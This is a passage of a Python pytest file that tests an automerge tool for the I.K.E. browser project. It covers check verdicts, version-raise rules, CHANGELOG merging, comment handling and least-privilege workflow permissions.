    assert len(said) == 1 and merge.VERDICT % (sha, "reserved") in said[0] and "@o" not in said[0], said
    with pytest.raises(RuntimeError, match="only the owner merges it"):
        merge.merge_it("o/r", p, sha)
    note = {"user": {"login": merge.BOT}, "body": merge.person_text(merge.RESERVED_WHY, "o", sha, "reserved")}
    calls.clear()
    assert merge.judge_pr("o/r", p, [note]) == "ready, it waits for the owner's signature" and calls == []


SKIPPED_FFMPEG = {"test": "tests/test_plasma.py::test_video", "area": "desktop integration", "junit": "junit.xml",
                  "reason": "ffmpeg not installed"}


@pytest.mark.parametrize("case, got, kind, why", [
    ("one check failing", lambda: cand(checks=_with("Arch Linux", conclusion="failure")),
     "person", "the check Arch Linux did not pass"),
    ("tests failing", lambda: cand(checks=_with("tests", conclusion="failure")), "person", "the check tests"),
    ("a check skipped", lambda: cand(checks=_with("sandbox", conclusion="skipped")),
     "person", "the check sandbox did not pass (skipped)"),
    # the newest run of a check is the commit's, when it is the bad one too
    ("a check failing when it ran again", lambda: cand(checks=_at(FULL_CHECKS, NOW)
                                                        + _again(when=LATER, conclusion="failure")),
     "person", "the check tests did not pass"),
    ("a check running again", lambda: cand(checks=_again(when=LATER, status="in_progress", conclusion=None)
                                           + _at(FULL_CHECKS, NOW)),
     "wait", "a check is still running: tests"),
    ("Arch not run", lambda: cand(checks=[c for c in FULL_CHECKS if c["name"] != "Arch Linux"]),
     "wait", "the check Arch Linux has not run on this commit yet"),
    ("Arch's run not there", lambda: cand(evidence={"runs": runs(**{"arch-packaging": None}), "skips": EXPECTED}),
     "person", "arch-packaging not verified (not run (yet) on this commit)"),
    ("a required category not run", lambda: cand(evidence={"runs": runs(**{"tests-kept": ""}), "skips": EXPECTED}),
     "person", "tests-kept not verified"),
    ("a required category skipped", lambda: cand(evidence={"runs": runs(**{"build": "skipped"}),
                                                           "skips": EXPECTED}),
     "person", "build not verified (the step was skipped)"),
    ("licences not up to date", lambda: cand(evidence={"runs": runs(licences="failure"), "skips": EXPECTED}),
     "person", "licences failed"),
    ("the sandbox job not run", lambda: cand(evidence={"runs": runs(sandbox=None), "skips": EXPECTED}),
     "person", "sandbox not verified"),
    ("a required test skipped", lambda: cand(evidence={"runs": runs(), "skips": EXPECTED + [SKIPPED_FFMPEG]}),
     "person", "a required test was skipped: tests/test_plasma.py::test_video (ffmpeg not installed)"),
    ("skips not readable", lambda: cand(evidence={"runs": runs(), "skips": None}),
     "person", "unit-integration not verified (the step passed, but its test results could not be read)"),
    ("an engine update: the lists' step skipped (a list not downloaded)",
     lambda: cand(files=[f("ike-adblock/Cargo.lock", ENGINE_LOCK)] + CAND_FILES[1:],
                  evidence={"runs": runs(filter_lists="skipped"), "skips": EXPECTED}),
     "person", "filter-lists not verified (the step was skipped)"),
    ("an engine update: its engine reads the lists worse than main's",
     lambda: cand(files=[f("ike-adblock/Cargo.lock", ENGINE_LOCK)] + CAND_FILES[1:],
                  evidence={"runs": runs(filter_lists="failure"), "skips": EXPECTED}),
     "person", "filter-lists failed"),
    ("a test file changed", lambda: fix_touching("tests/test_window.py"), "person", "a test file changed or removed"),
    ("a test file removed", lambda: fix_touching("tests/test_tabs.py", "removed"), "person", "a test file"),
    ("a conftest", lambda: fix_touching("ike/conftest.py"), "person", "a test file"),
    ("what judges the AIs", lambda: fix_touching("tools/test-categories.py"), "person", "never changed by an AI"),
    ("a workflow", lambda: fix_touching(".github/workflows/tests.yml"), "person", "a workflow"),
    ("a module a person reads", lambda: fix_touching("ike/updater.py"), "person", "ike/updater.py"),
    ("the update's commit beyond the update", lambda: cand(commits=[dict(MAINT, files=MAINT["files"] +
                                                                              ["ike/updater.py"]), FIX]),
     "person", "ike/updater.py: the update of crates may not change it"),
    ("a person's commit on the candidate", lambda: cand(commits=[MAINT, FIX, {"sha": "2" * 40, "files": [],
                                                                           "commit": {"message": "Fix by hand"}}]),
     "person", "a commit the automation did not write"),
    # the security update on a candidate's own branch: the engine's Cargo and licence files only, never the version
    ("the security update beyond the crates", lambda: cand(commits=[MAINT, dict(SECURITY_COMMIT, files=[
        "ike-adblock/Cargo.lock", "ike/updater.py"]), FIX]), "person", "ike/updater.py: the update's commit may not"),
    ("the security update moving a candidate's version", lambda: cand(commits=[MAINT, dict(SECURITY_COMMIT, files=[
        "ike-adblock/Cargo.lock", "ike/__init__.py"]), FIX]), "person", "ike/__init__.py: the update's commit may not"),
    ("the security update on main's fix branch", lambda: decide(commits=COMMITS + [SECURITY_COMMIT]),
     "person", "a commit the automatic fix did not write"),
    ("a commit's files not read", lambda: cand(commits=[dict(MAINT, files=None), FIX]),
     "person", "could not be read"),
    ("a file no commit accounts for", lambda: cand(files=CAND_FILES + [f("ike/tabs.py")]),
     "person", "no commit of the branch accounts for it"),
    ("version jump", lambda: cand(files=CAND_FILES[:3] + [f("ike/__init__.py", '@@ -5 +5 @@\n-__version__ = "1.1.19"\n'
                                                                                '+__version__ = "1.2.0"')]),
     "person", "the version jumps"),
    ("published, not raised", lambda: decide(pr(SECURITY_BRANCH), commits=[SECURITY_COMMIT],
                                             files=[f("ike-adblock/Cargo.lock", LOCK)], published=True),
     "person", "the version must be raised"),
    # 2026-11-22 (the owner's decision): M9's "one merge per unsigned version" became the version rule;
    # main holding an unsigned 1.1.19, a candidate raising it once more to 1.1.20 waits for a person
    # (the id of the case is kept: its reason still ends with "(M9)")
    ("main holds an unsigned merge", lambda: cand(main_version="1.1.19"), "person", "(M9)"),
    ("maintenance commit on an update branch", lambda: decide(pr(SECURITY_BRANCH), commits=[dict(
        MAINT, commit={"message": "maintenance: update bundled components for IKE 1.1.20"})],
                                                              files=[f("ike-adblock/Cargo.lock", LOCK)]),
     "person", "a trial or a maintenance candidate"),
    # rule 8: the proof's own fix waits for the proof, and never merges a tool that sees less than main's
    ("the proof's fix, the proof not run", lambda: proof_fix(checks=FULL_CHECKS),
     "wait", "the check fingerprinting proof has not run on this commit yet"),
    ("the proof's fix, the proof failed", lambda: proof_fix(checks=FULL_CHECKS + [PROOF_FAILED]),
     "person", "the check fingerprinting proof did not pass"),
    ("the proof's fix sees less", lambda: proof_fix(evidence=proof_seen("failure")),
     "person", "\"Nothing gets worse sees all main's\" failure on this commit"),
    ("the proof's fix, its comparison not run", lambda: proof_fix(evidence=VERIFIED),
     "person", "\"Nothing gets worse sees all main's\" has no result on this commit"),
])
def test_each_missing_piece_keeps_it_from_main_with_a_reason(case, got, kind, why):
    out = got()
    assert out[0] == kind and why in out[1], (case, out)


def test_chatgpt_and_people_never_merge_by_themselves(monkeypatch, capsys):
    gpt = FULL_CHECKS + [{"name": "guard", "status": "completed", "conclusion": "success"}]
    for ref in ("chatgpt/fix-1", "chatgpt/automation/daily-maintenance"):
        assert decide(pr(ref), commits=[{"commit": {"message": "Fix"}}], checks=gpt)[0] == "person"
    # nor a builder's branch of a component that has none, nor a reserved part's of no reserved part
    for ref in ("fix/1.1.22", "ui/1.1.22-desktops", "automation/verified-merge", "automation/update/",
                "automation/autofix-main-2", "automation/daily-maintenance", "main", "automation/builder/crates",
                "automation/reserved/tool-no-such"):
        assert not merge.verified_branch(ref), ref
        assert decide(pr(ref), commits=[MAINT, FIX], files=CAND_FILES)[0] == "person", ref
    # a person's pull request (ChatGPT's too) is not even read: the pass finds none of the automation
    calls = []
    for ref in ("fix/1.1.22", "chatgpt/fix-1"):
        person = dict(pr(ref), number=12)
        monkeypatch.setattr(merge, "api", lambda path: [person] if "pulls?state=open" in path else calls.append(path))
        monkeypatch.setattr(merge, "gh", lambda *a: calls.append(a))
        assert merge.main(["--repo", REPO]) == 0
        assert "#12" not in capsys.readouterr().out and calls == ["repos/%s/commits/main" % REPO]   # main's alone
        calls.clear()


def _main_world(monkeypatch, p, commits, files, checks, ran=1, behind=0, said=()):
    calls = []

    def api(path):
        calls.append(("api", path))
        if path.startswith("repos/o/r/pulls?"):
            return [p]
        if "/issues/7/comments?" in path:
            return list(said)
        if "/runs?created=" in path:
            return {"workflow_runs": []}                  # no review, no plan, no round asked lately
        if "/pulls/7/commits?" in path:
            return [{k: v for k, v in c.items() if k != "files"} for c in commits]
        if "/pulls/7/files?" in path:
            return [dict(x) for x in files]
        for c in commits:
            if path == "repos/o/r/commits/%s" % c["sha"]:
                return {"files": [{"filename": n} for n in c["files"]]}
        if "/check-runs" in path:
            return {"check_runs": checks}
        if "/actions/workflows/" in path and "/runs?head_sha=" in path:
            # each ran on it, or none
            return {"workflow_runs": [{"status": "completed", "conclusion": "success"}] * ran}
        if path.startswith("repos/o/r/compare/main..."):
            return {"behind_by": behind}                  # the refresh: up to date with main unless said
        if path == "repos/o/r/commits/main":
            return {"commit": {"committer": {"date": "2026-12-01T00:00:00Z"}}}      # main's newest commit
        raise AssertionError(path)
    monkeypatch.setattr(merge, "api", api)
    monkeypatch.setattr(merge, "gh", lambda *a: calls.append(("gh",) + a) or "[]")
    monkeypatch.setattr(merge, "file_at", lambda repo, name, ref: BASE if ref == "b" * 40
                        else BASE.replace("return 1", "return 2"))
    # main's 1.1.19 is published and the candidate raises it to 1.1.20 (the version rule)
    monkeypatch.setattr(merge, "released", lambda *a: True)
    monkeypatch.setattr(merge, "version_of_main", lambda repo: "1.1.19")
    monkeypatch.setattr(merge, "gather_evidence", lambda repo, sha, ref="", commits=(): with_no_regression(VERIFIED))
    # the full automation: the AI reviewer approved this commit (tools/ai-review.py)
    monkeypatch.setattr(merge, "gather_review", lambda repo, n, sha: approved(sha))
    return calls


def test_after_a_merge_the_release_notice_starts(monkeypatch):
    """A fully verified candidate, through main(): merged at exactly its commit with the workflow's
    token, then main's Tests, Security and Arch Linux start; their merge-ready jobs on main ask
    release-ready.yml, which tells the owner a version is ready to sign. Security is its own commit's
    (2026-12-07): no issue or ledger about another component is read, so none holds it (_main_world's
    api refuses any other path)."""
    sha = "c" * 40
    p = dict(pr(CAND), head={"ref": CAND, "sha": sha, "repo": {"full_name": "o/r"}}, base={"ref": "main",
                                                                                         "sha": "b" * 40})
    calls = _main_world(monkeypatch, p, [MAINT, FIX], CAND_FILES, FULL_CHECKS)
    assert merge.main(["--repo", "o/r"]) == 0
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    put = [c for c in flat if c.startswith("api -X PUT repos/o/r/pulls/7/merge")]
    assert len(put) == 1 and "merge_method=merge" in put[0] and "sha=" + sha in put[0], flat
    assert "(merged by itself" in put[0]                               # listed in the signing notice
    assert flat.index("pr ready 7 --repo o/r") < flat.index(put[0])    # a draft is made ready first
    for workflow in ("tests.yml", "security.yml", "arch.yml"):
        assert "workflow run %s --repo o/r --ref main" % workflow in flat, flat
    # Arch Linux had run on the commit: not started again
    assert not any(c.startswith("workflow run arch.yml --repo o/r --ref " + CAND) for c in flat)
    # (their merge-ready jobs: test_the_token_rights_are_the_least_needed; what they ask, test_automation.py)
    rr = (WORKFLOWS / "release-ready.yml").read_text()
    assert "workflow_dispatch:" in rr and "tools/release-gate.py" in rr


@pytest.mark.parametrize("check", ["rust-advisories", "sandbox"])
def test_a_candidate_whose_own_security_check_failed_is_not_merged(monkeypatch, check):
    """Its own commit's advisories or sandbox failed: not merged, one informational comment (no one
    named), retrying, its checks started once more; the same failure after them goes to the AI fix, whatever
    the check's conclusion (2026-12-21: a check timed out is no wait for ever either)."""
    sha = "c" * 40
    p = dict(pr(CAND), head={"ref": CAND, "sha": sha, "repo": {"full_name": "o/r"}}, base={"ref": "main",
                                                                                         "sha": "b" * 40})
    calls = _main_world(monkeypatch, p, [MAINT, FIX], CAND_FILES, _with(check, conclusion="failure"), ran=0)
    assert merge.main(["--repo", "o/r"]) == 0
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    # Tests, Security and Arch Linux had not run on the commit: started on its branch (2026-12-07: a lost event
    # left a pull request waiting for its Tests for ever), and nothing is judged before they end
    assert flat == ["workflow run %s --repo o/r --ref %s" % (workflow, CAND) for workflow in sorted(merge.RUNS)]
    calls = _main_world(monkeypatch, p, [MAINT, FIX], CAND_FILES, _with(check, conclusion="failure"))
    assert merge.main(["--repo", "o/r"]) == 0
    flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
    assert not any("/merge" in c or "autofix.yml" in c for c in flat), flat
    assert [c for c in flat if c.startswith("workflow run")] == [
        "workflow run %s --repo o/r --ref %s" % (workflow, CAND) for workflow in merge.RUNS]
    said = [c for c in flat if c.startswith("pr comment 7")]
    assert len(said) == 1 and "@o" not in said[0] and "the check %s did not pass" % check in said[0]
    assert merge.VERDICT % (sha, "retrying") in said[0] and merge.NEXT_MARK % "checks" in said[0]
    # a round of the fix still at work on the commit: nothing started beside it, its push wakes the judge
    dated = dict(FIX, commit=dict(FIX["commit"], committer={"date": "2026-12-07T04:00:00Z"}))
    calls = _main_world(monkeypatch, p, [MAINT, dated], CAND_FILES, _with(check, conclusion="failure"))
    world = merge.api
    monkeypatch.setattr(merge, "api", lambda path: {"workflow_runs": [
        {"display_title": "AUTOMAT fix %s round 1" % CAND, "status": "in_progress"}]}
        if "/automat-fix.yml/runs?" in path else world(path))
    assert merge.main(["--repo", "o/r"]) == 0
    assert not any(c[0] == "gh" and "workflow" in c[1:3] for c in calls), calls
    # 2026-12-07: they ran again and the same failure is back: the AI fix, not a rerun for ever
    monkeypatch.setenv("GITHUB_RUN_ID", "99")
    for conclusion in ("failure", "timed_out"):
        note = {"id": 5, "user": {"login": merge.BOT}, "body": merge.person_text(
            "the check %s did not pass" % check, "o", sha, "checks", now=dt.datetime(2026, 12, 6, 5,
                                                                                  tzinfo=dt.timezone.utc))}
        checks = _with(check, conclusion=conclusion, started_at="2026-12-07T05:30:00Z")
        calls = _main_world(monkeypatch, p, [MAINT, FIX], CAND_FILES, checks, said=[note])
        monkeypatch.setattr(merge, "gh", lambda *a, **kw: calls.append(("gh",) + a) or (
            json.dumps([note]) if "--jq" in a else "[]"))
        assert merge.main(["--repo", "o/r"]) == 0
        flat = [" ".join(map(str, c[1:])) for c in calls if c[0] == "gh"]
        assert [c for c in flat if c.startswith("workflow run")] == [
            "workflow run autofix.yml --repo o/r --ref main -f run_id=99 -f work=refused/" + sha], flat
        assert any(c.startswith("api -X PATCH repos/o/r/issues/comments/5") and merge.NEXT_MARK % "fix" in c
                   for c in flat)


def test_the_one_comment_is_edited_not_repeated(monkeypatch):
    calls, said = [], []

    def gh(*a):
        calls.append(a)
        return json.dumps(said)
    monkeypatch.setattr(merge, "gh", gh)
    merge.tell_person("o/r", 7, "the check tests did not pass", "owner", "c" * 40)
    # since the full automation the comment asks nothing of anyone
    assert calls[-1][:2] == ("pr", "comment") and "Nota informativa, non serve fare niente" in calls[-1][-1]
    assert "@owner" not in calls[-1][-1] and merge.NEXT_MARK % "judge" in calls[-1][-1]
    said.append({"id": 55, "body": calls[-1][-1]})
    calls.clear()
    merge.tell_person("o/r", 7, "the check tests did not pass", "owner", "c" * 40)
    assert len(calls) == 1                                               # the same: nothing written
    merge.tell_person("o/r", 7, "not fully verified: build failed", "owner", "d" * 40)
    assert calls[-1][:4] == ("api", "-X", "PATCH", "repos/o/r/issues/comments/55")
    assert merge.VERDICT % ("d" * 40, "retrying") in calls[-1][-1]
    assert not any(c[:2] == ("pr", "comment") for c in calls[1:])
    # the note is found past the first hundred comments (one list a page): never a second one (2026-12-21, #550)
    monkeypatch.setattr(merge, "gh", lambda *a: calls.append(a) or ("[]\n" + json.dumps(said) if "--jq" in a else ""))
    calls.clear()
    merge.tell_person("o/r", 7, "not fully verified: x", "owner", "d" * 40)
    assert "--paginate" in calls[0] and calls[-1][:4] == ("api", "-X", "PATCH", "repos/o/r/issues/comments/55")


def test_the_ledger_shows_a_held_candidate_as_retrying():
    """The ledger decides a candidate from the checks of its commit; when tools/automerge.py held that
    very commit (its one comment says why) it is tried again, never "passed" and never blocked (2026-12-07)."""
    ledger = load("maintenance-ledger")
    sha = "c" * 40
    base = {"sha": sha, "pr": 43, "runs": runs(), "skips": []}
    assert ledger._candidate_verdict({"candidate": base})[0] == "passed"
    held = dict(base, merge={"sha": sha, "why": "not fully verified: build failed"})
    state, reason, _url = ledger._candidate_verdict({"candidate": held})
    assert state == "retrying" and "build failed" in reason and "#43" in reason
    older = dict(base, merge={"sha": "d" * 40, "why": "x"})      # an older commit's verdict
    assert ledger._candidate_verdict({"candidate": older})[0] == "passed"
    # read back from the one comment (GET calls only)
    body = merge.person_text("not fully verified: build failed", "o", sha)

    def api(path, method="GET", data=None, raw=False):
        assert method == "GET"
        if "/pulls?" in path:
            return [{"number": 43, "html_url": "u", "head": {"sha": sha, "ref": CAND}}]
        if "/runs?" in path:
            return {"workflow_runs": []}
        if "/compare/" in path:
            return {"commits": []}
        if "/issues?" in path:
            return []
        if "/issues/43/comments" in path:
            return [{"user": {"login": ledger.BOT}, "body": body}]
        raise RuntimeError("HTTP 404")
    cand_ = ledger.gather("o/r", api)["update_branches"][CAND]
    assert cand_["merge"] == {"sha": sha, "why": "not fully verified: build failed"}


def test_arch_linux_runs_on_the_candidate(monkeypatch):
    """Arch Linux must have passed on the commit: tools/automerge.py starts it, Tests and Security too, on any
    branch of the automation where it has not run (a run waiting for an approval is no run; one still running is
    left to run). Only the merge starts them (2026-12-21): the daily maintenance wakes it after its push.
    (arch.yml's own merge-ready and hand-over: test_the_token_rights_are_the_least_needed)"""
    publish = (WORKFLOWS / "daily-maintenance.yml").read_text().split("\n  publish:\n", 1)[1]
    assert "gh workflow run arch.yml" not in publish and "gh workflow run tests.yml" not in publish
    assert 'retry gh workflow run automerge.yml --ref main -f sha="$sha"' in publish
    calls = []
    monkeypatch.setattr(merge, "gh", lambda *a: calls.append(a))
    ran = {"tests.yml": [], "security.yml": [{"conclusion": "action_required"}],
           "arch.yml": [{"status": "in_progress", "conclusion": None, "run_started_at": merge.stamp()}]}
    monkeypatch.setattr(merge, "api", lambda path: {"workflow_runs": ran[path.split("/")[5]]})
    runs = merge.commit_runs("o/r", CAND, "c" * 40, [])
    assert runs == {"tests.yml": [], "security.yml": [], "arch.yml": ran["arch.yml"]}
    again, owed = merge.owed_runs("o/r", [], runs, merge.RUNS)
    assert merge.start_owed("o/r", CAND, again, owed) == ["security.yml", "tests.yml"]
    assert calls == [("workflow", "run", w, "--repo", "o/r", "--ref", CAND) for w in ("security.yml", "tests.yml")]
    # a lost run is started again at once on a commit, then once an hour (an outage: never on every pass)
    lost = {"status": "completed", "conclusion": "cancelled", "created_at": merge.stamp()}
    assert merge.owed_runs("o/r", [], {"arch.yml": [lost]}, merge.RUNS)[1] == ["arch.yml"]
    twice = [lost, dict(lost, conclusion="startup_failure")]
    assert merge.owed_runs("o/r", [], {"arch.yml": twice}, merge.RUNS) == ([], [])
    twice[0] = dict(lost, created_at="2026-12-07T10:00:00Z")
    assert merge.owed_runs("o/r", [], {"arch.yml": twice}, merge.RUNS)[1] == ["arch.yml"]


def test_the_merge_and_the_candidates_agree_on_the_version_files():
    """tools/automerge.py and tools/update-candidates.py agree on the files that carry the version."""
    assert merge.VERSION_FILES == load("update-candidates").VERSION_FILES == (
        "ike/__init__.py", "PKGBUILD", "README.md", "CHANGELOG.md")


def test_what_a_merge_needs_from_the_test_categories():
    """One rule for every change (the owner, 2026-12-07): the owner's checks (tests, sandbox, Security,
    Arch Linux), the licences, no test lost and "Nothing gets worse", whatever the change touches."""
    assert set(tc.CATEGORIES) == {"lint", "unit-integration", "rust", "licences", "tests-kept", "build", "installed",
                                "arch-packaging", "sandbox", "advisories", "filter-lists", "no-regression"}
    assert tc.verdict(tc.verify(tc.CATEGORIES, tc.results_from_runs(runs()), [])) == "passed"
    assert tc.verdict(tc.verify(tc.CATEGORIES, tc.results_from_runs(runs(sandbox=None)), [])) == "not verified"
    assert tc.unexpected_skips(EXPECTED) == [] and tc.unexpected_skips(EXPECTED + [SKIPPED_FFMPEG]) == [SKIPPED_FFMPEG]
    assert tc.unexpected_skips([{"reason": "desktop gnome: GTK 3 is not installed"}]) == []
    assert tc.unexpected_skips([{"reason": ""}]) == [{"reason": ""}]


def test_the_token_rights_are_the_least_needed():
    """automerge.yml: nothing at the top; the judge's one pass (2026-12-21), from main's own copy of the rules, with
    the right to write the contents for the merge; the jobs that ask for the merge only start workflows."""
    am = (WORKFLOWS / "automerge.yml").read_text()
    assert "\npermissions: {}\n" in am
    jobs = re.split(r"^  ([a-z-]+):\n", am.split("\njobs:\n", 1)[1], flags=re.M)
    assert jobs[1::2] == ["merge"]

    def rights(job):
        return dict(re.findall(r"^      ([a-z-]+): (read|write)\b", job.split("permissions:\n", 1)[1]
                               .split("    steps:", 1)[0], re.M))
    assert rights(jobs[2]) == {"contents": "write", "pull-requests": "write", "issues": "read", "actions": "write",
                               "checks": "read", "statuses": "read"}       # (read: the status of the two AI reviewers)
    assert am.count("contents: write") == 1
    assert "ref: main" in jobs[2] and "persist-credentials: false" in jobs[2]
    assert "python3 -I tools/automerge.py" in jobs[2]
    assert "pull_request_target" not in am
    # hand-over and merge-ready of the three: one action decides which runs and branches ask (2026-12-07: three
    # copies had drifted; test_automation.py runs it), with the right to start workflows and to read that action;
    # a cancelled run is no failure (its gate runs and fails, and is not handed over)
    # the daily maintenance too (2026-12-19, jam 42): rehearsed on a fix's branch it is that fix's proof, and nobody
    # was told when it ended; its passed run asks for the merge there only, never on main (the release notice)
    proved = "${{ !failure() && !cancelled() && github.ref != 'refs/heads/main' }}"
    for name, hand, ready, passed in (
            ("tests.yml", "tests", "tests", "success()"), ("arch.yml", "arch", "arch", "success()"),
            ("security.yml", "[sandbox, rust-advisories]", "sandbox", "success()"),
            ("daily-maintenance.yml", "[plan-candidates, close-superseded, candidate, publish]",
             "[plan-candidates, candidate]", proved)):
        text = (WORKFLOWS / name).read_text()
        for job, needs, cond, ask in (("hand-over", hand, "failure() && !cancelled()", "fix"),
                                      ("merge-ready", ready, passed, "merge")):
            body = re.split(r"\n  [a-z-]+:\n", text.split("\n  %s:\n" % job, 1)[1] + "\n", maxsplit=1)[0]
            assert body.startswith("    needs: %s\n    if: %s\n" % (needs, cond)), (name, job)
            assert "${{" not in body.replace(proved, ""), (name, job)
            assert "permissions:\n      actions: write\n      contents: read " in body, (name, job)
            assert "sparse-checkout: .github/actions/automat-dispatch\n" in body and "persist-credentials: false" in body
            assert "uses: ./.github/actions/automat-dispatch\n        with:\n          ask: %s\n" % ask in body
            assert ("every-run: true" in body) == ((name, job) == ("security.yml", "hand-over")), (name, job)
    assert "permissions: {}" in (WORKFLOWS / "release-ready.yml").read_text()


# --- everything automatic and verified converges into main (2026-11-22, the owner's decision) ------
# Several verified merges go into one unpublished version (M9 dropped for the automation's own pull
# requests; a second raise on top waits), a verified candidate behind main is refreshed (main merged
# into its branch, CHANGELOG and version files resolved, anything else for a person), the refresh
# commit is checked again from git, the others are judged again after each merge, and the owner gets
# one notice per version.

DARK = "automation/update/darkreader"
DARK_COMMIT = {"sha": "d" * 40, "commit": {"message": "update: darkreader 4.9.135 -> 4.9.136 (no AI)\n\nMade by"},
               "files": ["ike/resources/darkreader-data.json", "ike/__init__.py", "PKGBUILD", "README.md",
                         "CHANGELOG.md"]}
DARK_BULLET = "- Dark Reader (lists): 4.9.135 -> 4.9.136"
DARK_DATA = f("ike/resources/darkreader-data.json", '@@ -1 +1 @@\n-{"a": 1}\n+{"a": 2}')


def raise_to(old, new, heading=True):
    """The version files of a candidate made by tools/prepare-maintenance.py (old -> new)."""
    log = "@@ -2,0 +3,3 @@\n+## %s\n+\n+%s" % (new, DARK_BULLET) if heading else "@@ -4,0 +5 @@\n+" + DARK_BULLET
    return [f("ike/__init__.py", '@@ -5 +5 @@\n-__version__ = "%s"\n+__version__ = "%s"' % (old, new)),
            f("PKGBUILD", "@@ -6 +6 @@\n-pkgver=%s\n+pkgver=%s" % (old, new)),
            f("README.md", "@@ -12 +12 @@\n-**Version %s** - see [CHANGELOG.md](CHANGELOG.md).\n"
                           "+**Version %s** - see [CHANGELOG.md](CHANGELOG.md)." % (old, new)),
            f("CHANGELOG.md", log)]


def dark(files, commits=(DARK_COMMIT,), **kw):
    kw.setdefault("main_version", "1.1.23")
    return decide(pr(DARK), commits=list(commits), files=files, **kw)


def refresh_commit(verdict=""):
    c = {"sha": "5" * 40, "commit": {"message": "refresh: main %s into %s (tools/automerge.py, no AI)\n\nx"
                                                % ("6" * 40, DARK)}, "files": ["ike-adblock/Cargo.lock"]}
    if verdict is not None:
        c["refresh"] = verdict
    return c


def test_several_verified_merges_go_into_one_unpublished_version():
    """main already holds 1.1.23 merged by itself and not signed (unread): the next verified candidate
    of the same version merges too (M9 asserted "person" here; the owner's decision replaced it)."""
    # made before main was raised: it raises 1.1.22 -> 1.1.23, main's own unpublished version
    assert dark([DARK_DATA] + raise_to("1.1.22", "1.1.23")) == ("merge", "")
    # refreshed with main: nothing of the version left to raise, only its CHANGELOG line
    after = [DARK_DATA, f("CHANGELOG.md", "@@ -4,0 +5 @@\n+" + DARK_BULLET)]
    assert dark(after, commits=[DARK_COMMIT, refresh_commit()]) == ("merge", "")
    # the test packages ship nothing: they go in whatever main's version is
    libs = {"sha": "1" * 40, "commit": {"message": "update: test-libs certifi 1 -> certifi 2 (no AI)"},
            "files": ["tools/test-requirements.txt"]}
    req = [f("tools/test-requirements.txt", "@@ -1 +1 @@\n-certifi==1\n+certifi==2")]
    for published in (False, True):
        assert decide(pr("automation/update/test-libs"), commits=[libs], files=req,
                      published=published, main_version="1.1.23") == ("merge", "")
    # main's version published: the first candidate raises it to the next one
    assert dark([DARK_DATA] + raise_to("1.1.22", "1.1.23"), published=True, main_version="1.1.22") == ("merge", "")
    # made while main's version was not published (kept), then main's was signed: the refresh raises it (no AI may),
    # and the version files only it wrote are judged as the version moves
    kept = dict(DARK_COMMIT, files=["ike/resources/darkreader-data.json", "CHANGELOG.md"])
    raised = refresh_commit()
    raised["commit"] = {"message": raised["commit"]["message"].replace(" (tools/", ", version raised (tools/")}
    files = [DARK_DATA] + raise_to("1.1.23", "1.1.24")
    assert dark(files, commits=[kept, raised], published=True) == ("merge", "")
    assert "no commit of the branch accounts for it" in dark(files, commits=[kept, refresh_commit()], published=True)[1]


def test_a_second_version_raise_is_refused():
    cases = {
        # 1.1.24 while 1.1.23 is not published
        "second raise": dark([DARK_DATA] + raise_to("1.1.23", "1.1.24")),
        # main's 1.1.23 published meanwhile: the candidate's 1.1.23 would never reach the users
        "published same": dark([DARK_DATA] + raise_to("1.1.22", "1.1.23"), published=True),
        # a CHANGELOG heading of another version than main's unpublished one, with no raise
        "other heading": dark([DARK_DATA, f("CHANGELOG.md", "@@ -2,0 +3,3 @@\n+## 1.1.24\n+\n+" + DARK_BULLET)]),
        # main's version not readable: no merge
        "unknown": dark([DARK_DATA] + raise_to("1.1.22", "1.1.23"), main_version=""),
    }
    assert cases["second raise"] == ("person", "a second version raise: main's 1.1.23 is not published yet and "
                                               "the pull request sets 1.1.24; it goes into 1.1.23, signed first (M9)")
    assert cases["published same"][1].startswith("main's version 1.1.23 is published already: the version must be "
                                                 "raised to 1.1.24")
    assert "a heading of another version (1.1.24" in cases["other heading"][1]
    assert cases["unknown"] == ("person", "main's version could not be read")
    assert all(v[0] == "person" for v in cases.values()), cases
    assert merge.next_version("1.1.23") == "1.1.24" and merge.version_rule([], "1.1.23", False) == ""


def test_the_changelog_union_is_exact():
    base = "# Changelog\n\n## 1.1.22\n\nTwo things:\n\n- old one\n"
    main = "# Changelog\n\n## 1.1.23\n\n- Rust crates: 88 -> 88\n\n## 1.1.22\n\nTwo things:\n\n- old one\n"
    ours = "# Changelog\n\n## 1.1.23\n\n%s\n\n## 1.1.22\n\nTwo things:\n\n- old one\n" % DARK_BULLET
    text, why = merge.changelog_union(base, ours, main, "1.1.23")
    assert why == "" and text == ("# Changelog\n\n## 1.1.23\n\n- Rust crates: 88 -> 88\n%s\n\n## 1.1.22\n\n"
                                  "Two things:\n\n- old one\n" % DARK_BULLET)
    # a line both have is there once
    both = ours.replace(DARK_BULLET, DARK_BULLET + "\n- Rust crates: 88 -> 88")
    assert merge.changelog_union(base, both, main, "1.1.23") == (text, "")
    assert merge.changelog_union(main, text, text, "1.1.23") == (text, "")
    # more than new bullet lines of that version, or main's first section another version: a person
    assert merge.changelog_union(base, base.replace("- old one", "- changed"), main, "1.1.23")[0] == ""
    assert merge.changelog_union(base, ours.replace("- Dark", "Some text\n- Dark"), main, "1.1.23")[0] == ""
    assert merge.changelog_union(base, ours, base, "1.1.23")[1] == "CHANGELOG.md: main's has no single ## 1.1.23 section"


def _world(tmp_path):
    """A repository like I.K.E.'s: 1.1.22 published; the crates' candidate merged into main (1.1.23,
    unpublished); the Dark Reader and uBlock Origin candidates made from the old main."""
    import subprocess
    import sys
    repo = tmp_path / "r"
    repo.mkdir()

    def git(*a):
        return subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", *a], cwd=repo, check=True,
                              capture_output=True, text=True).stdout.strip()

    def write(name, text):
        (repo / name).parent.mkdir(parents=True, exist_ok=True)
        (repo / name).write_text(text)

    def candidate(branch, start, files, bullet):
        git("checkout", "-q", "-B", branch, start)
        for name, text in files.items():
            write(name, text)
        subprocess.run([sys.executable, str(ROOT / "tools/prepare-maintenance.py"), "--root", str(repo),
                        "--base-version", "1.1.22", "--bullet", bullet], check=True, capture_output=True)
        git("add", "-A")
        git("commit", "-q", "-m", "update: %s a -> b (no AI)" % branch.rsplit("/", 1)[-1])
        return git("rev-parse", "HEAD")
    git("init", "-q", "-b", "main")
    write("CHANGELOG.md", "# Changelog\n\n## 1.1.22\n\nTwo things:\n\n- old one\n")
    write("ike/__init__.py", '"""I.K.E."""\n\n__version__ = "1.1.22"\n')
    write("PKGBUILD", "pkgname=ike-browser\npkgver=1.1.22\npkgrel=1\n")
